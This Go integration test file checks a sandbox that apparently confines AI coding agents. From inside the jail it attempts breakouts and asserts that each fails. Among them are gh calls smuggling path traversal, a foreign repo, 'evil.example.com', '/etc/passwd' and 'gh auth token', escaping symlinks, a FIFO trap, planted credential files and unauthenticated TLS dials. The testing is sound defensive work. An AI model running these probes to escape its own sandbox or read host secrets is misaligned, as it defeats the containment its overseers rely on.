package integration

// adversarial_breakout_test.go is the Linux half of the live-jail adversarial breakout suite
// (docs/reference/security-audit-and-operating-principles.md §2.2): an attacker inside a real jail
// tries the vectors that table names, and each probe asserts the defense the table promises.
// The macOS half is the breakout_* cases in macosuserdenydefault_test.go.
//
// > [!WARNING]
// > Under podman-in-podman the CLI forces `--net=host` and `--userns=host`, so a nested run
// > cannot verify the loopback-TLS or rootless-only probes. Report
// > `podman info --format '{{.Host.Security.Rootless}}'` with any claim made from a run.
//
// None of these tests may be parallel: the package runs serially by design.

import (
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
)

// TestAdversarialBreakoutGHFlagSmuggling: a refused or out-of-scope `gh` call is refused in the
// jail with a non-zero exit and never reaches the host's gh. The host gh here is the fake of
// githubbroker_test.go, which logs every argv it is handed.
func TestAdversarialBreakoutGHFlagSmuggling(t *testing.T) {
	fx := newGitHubBrokerFixture(t)
	fx.recordScope(t, "yolo-it/app")

	// Each attack carries a marker no legitimate call does, so the host gh's argv log can be
	// searched for it.
	attacks := []struct{ cmd, marker string }{
		{"gh api repos/o/r/../../other/x", "other/x"},
		{"gh api repos/yolo-it/app/%2e%2e/%2e%2e/other/x", "other/x"},
		{"gh pr view 1 -R other/private", "other/private"},
		{"gh pr view 1 --repo=other/private", "other/private"},
		{"gh pr view 1 --hostname evil.example.com", "evil.example.com"},
		{"gh api repos/yolo-it/app/issues --input=/etc/passwd", "/etc/passwd"},
		{"gh api repos/yolo-it/app/issues -F body=@/etc/hostname", "body=@"},
		{"gh workflow run ci.yml --ref evil-ref", "evil-ref"},
		{"gh auth token", "auth token"},
	}
	cmds := make([]string, len(attacks))
	for i, a := range attacks {
		cmds[i] = a.cmd
	}
	r := runCommand(t, fx.dir, []string{"run", "--", "bash", "-lc", ghScript(cmds...)}, fx.opts...)
	for i, a := range attacks {
		marker := "RC" + string(rune('A'+i)) + "="
		line := ""
		for _, l := range strings.Split(r.stdout, "\n") {
			if strings.HasPrefix(strings.TrimSpace(l), marker) {
				line = strings.TrimSpace(l)
			}
		}
		if line == "" {
			t.Fatalf("no exit code reported for %q (the jail may not have launched):\n%s", a.cmd, lastLines(r.combined(), 40))
		}
		if line == marker+"0" {
			t.Errorf("%q was accepted by the broker (exit 0)", a.cmd)
		}
	}
	log, err := os.ReadFile(fx.argvLog)
	if err != nil {
		t.Fatalf("reading the fake host gh's argv log: %v", err)
	}
	for _, a := range attacks {
		for _, l := range strings.Split(string(log), "\n") {
			// NewRunner's own startup reads (--version, auth token --hostname github.com for
			// redaction, and auth status for host login metadata) are not refused calls;
			// assertGitHubBrokerRead in githubbroker_test.go allows the same startup lines.
			if l == "--version" || l == "auth token --hostname github.com" ||
				l == "auth status --hostname github.com --active --json hosts" {
				continue
			}
			if strings.Contains(l, a.marker) {
				t.Errorf("the host gh was invoked for the refused call %q: %q", a.cmd, l)
			}
		}
	}
	if strings.Contains(r.combined(), fakeGHToken) {
		t.Errorf("the host gh token reached the jail's output")
	}
}

// TestAdversarialBreakoutWorkspaceSkillTraps: a workspace skill tree holding an escaping
// symlink and a FIFO at SKILL.md does not hang the launch, and delivers no host bytes.
func TestAdversarialBreakoutWorkspaceSkillTraps(t *testing.T) {
	requireJail(t)
	nonce := acParityNonce()
	dir := writeProject(t, `{}`)
	packHome(t, `{"packs": ["claude", "codex"]}`)

	outside := resolvedTempDir(t)
	secret := filepath.Join(outside, "host-secret")
	if err := os.WriteFile(secret, []byte("HOSTSECRET-"+nonce+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	escape := filepath.Join(dir, ".claude", "skills", "escape", "SKILL.md")
	if err := os.MkdirAll(filepath.Dir(escape), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(secret, escape); err != nil {
		t.Fatal(err)
	}
	dotdot := filepath.Join(dir, ".agents", "skills", "dotdot", "SKILL.md")
	if err := os.MkdirAll(filepath.Dir(dotdot), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("../../../../../../../../etc/hostname", dotdot); err != nil {
		t.Fatal(err)
	}
	loop := filepath.Join(dir, ".agents", "skills", "loop")
	if err := os.MkdirAll(loop, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/workspace/.agents/skills/loop/SKILL.md", filepath.Join(loop, "SKILL.md")); err != nil {
		t.Fatal(err)
	}
	fifo := filepath.Join(dir, ".agents", "skills", "fifo", "SKILL.md")
	if err := os.MkdirAll(filepath.Dir(fifo), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := syscall.Mkfifo(fifo, 0o644); err != nil {
		t.Fatal(err)
	}

	// A hang fails through the harness's launch timeout (YOLO_TEST_JAIL_TIMEOUT).
	r := runYolo(t, dir, `echo LAUNCHED; grep -rl HOSTSECRET-`+nonce+` /home/agent/.claude /home/agent/.codex /home/agent/.agents 2>/dev/null; echo SCAN_DONE`)
	if r.rc != 0 || !strings.Contains(r.stdout, "LAUNCHED") || !strings.Contains(r.stdout, "SCAN_DONE") {
		t.Fatalf("the launch with trapped skills did not complete cleanly (rc %d):\n%s", r.rc, lastLines(r.combined(), 40))
	}
	if strings.Contains(r.stdout, "HOSTSECRET") || strings.Contains(strings.ReplaceAll(r.stdout, "LAUNCHED", ""), "/home/agent/") {
		t.Errorf("a trapped skill delivered host bytes into the jail:\n%s", r.stdout)
	}
}

// TestAdversarialBreakoutHostCredentialFilesAbsent: the host's npm and Cargo credential files
// are never mounted by hostcas aliasing; the jail sees none of their bytes.
func TestAdversarialBreakoutHostCredentialFilesAbsent(t *testing.T) {
	requireJail(t)
	nonce := acParityNonce()
	dir := writeProject(t, `{}`)
	home := os.Getenv("HOME")
	plant := map[string]string{
		".npmrc":                  "//registry.npmjs.org/:_authToken=NPMSECRET-" + nonce + "\n",
		".cargo/credentials.toml": "[registry]\ntoken = \"CARGOSECRET-" + nonce + "\"\n",
		".cargo/credentials":      "[registry]\ntoken = \"CARGOSECRET-" + nonce + "\"\n",
		".config/pip/pip.conf":    "[global]\nindex-url = https://u:PIPSECRET-" + nonce + "@x.example/\n",
	}
	for rel, body := range plant {
		p := filepath.Join(home, rel)
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	r := runYolo(t, dir, `echo UP; for f in ~/.npmrc ~/.cargo/credentials.toml ~/.cargo/credentials; do `+
		`if [ -e "$f" ] && grep -q SECRET-`+nonce+` "$f" 2>/dev/null; then echo "LEAK $f"; fi; done; `+
		`grep -rl SECRET-`+nonce+` ~/.cargo ~/.npm ~/.config 2>/dev/null | sed 's/^/LEAK /'; echo DONE`)
	if r.rc != 0 || !strings.Contains(r.stdout, "UP") || !strings.Contains(r.stdout, "DONE") {
		t.Fatalf("the probe did not run (rc %d):\n%s", r.rc, lastLines(r.combined(), 40))
	}
	if strings.Contains(r.stdout, "LEAK") {
		t.Errorf("a host credential file is readable in the jail:\n%s", r.stdout)
	}
}

// TestAdversarialBreakoutUnauthenticatedTransportDial: a TLS dial to a published loopback-TLS
// endpoint that presents no bearer token is dropped before the server speaks. Needs a REAL
// rootless host or CI to be meaningful for reachability (see the header).
func TestAdversarialBreakoutUnauthenticatedTransportDial(t *testing.T) {
	requireJail(t)
	dir := writeProjectWithPacks(t, `{"network": {"mode": "bridge"}}`, "claude")
	// Only the address is read from an endpoint file: the rest of the line is the credential.
	r := runYolo(t, dir, `
probed=0
for f in /run/yolo-services/*.endpoint; do
  [ -e "$f" ] || continue
  probed=$((probed+1))
  addr=$(awk '{print $1}' "$f")
  n=$(printf 'no-token\n' | timeout 15 openssl s_client -quiet -connect "$addr" 2>/dev/null | wc -c)
  echo "BYTES $(basename "$f" .endpoint) $n"
done
echo "PROBED $probed"
`)
	if !strings.Contains(r.stdout, "PROBED ") {
		t.Fatalf("the probe never reported (rc %d):\n%s", r.rc, lastLines(r.combined(), 40))
	}
	if strings.Contains(r.stdout, "PROBED 0") {
		t.Skip("this jail published no loopback-TLS endpoint, so there is nothing to dial")
	}
	for _, l := range strings.Split(r.stdout, "\n") {
		if f := strings.Fields(l); len(f) == 3 && f[0] == "BYTES" && f[2] != "0" {
			t.Errorf("endpoint %s answered an unauthenticated dial with %s bytes", f[1], f[2])
		}
	}
}

// TestAdversarialBreakoutWorkspaceSymlinkEscape: a symlink in the workspace that points at a
// host path outside it (an absolute target and a ../ climb) resolves to nothing readable in
// the jail, because the jail mounts the workspace and not the rest of the host. This is the
// symlink-containment boundary of docs/design/anti-slop-and-test-overhaul.md (AS-D2 area).
func TestAdversarialBreakoutWorkspaceSymlinkEscape(t *testing.T) {
	requireJail(t)
	nonce := acParityNonce()
	dir := writeProject(t, `{}`)
	secretDir := t.TempDir()
	secret := filepath.Join(secretDir, "host-secret")
	if err := os.WriteFile(secret, []byte("HOSTSECRET-"+nonce+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(secret, filepath.Join(dir, "abs-link")); err != nil {
		t.Fatal(err)
	}
	if rel, err := filepath.Rel(dir, secret); err == nil {
		if err := os.Symlink(rel, filepath.Join(dir, "rel-link")); err != nil {
			t.Fatal(err)
		}
	}
	r := runYolo(t, dir, `echo UP; cat /workspace/abs-link /workspace/rel-link 2>&1; echo DONE`)
	if r.rc != 0 || !strings.Contains(r.stdout, "UP") || !strings.Contains(r.stdout, "DONE") {
		t.Fatalf("the probe did not run (rc %d):\n%s", r.rc, lastLines(r.combined(), 40))
	}
	if strings.Contains(r.stdout, "HOSTSECRET-"+nonce) {
		t.Errorf("a workspace symlink read a host file outside the workspace:\n%s", r.stdout)
	}
}
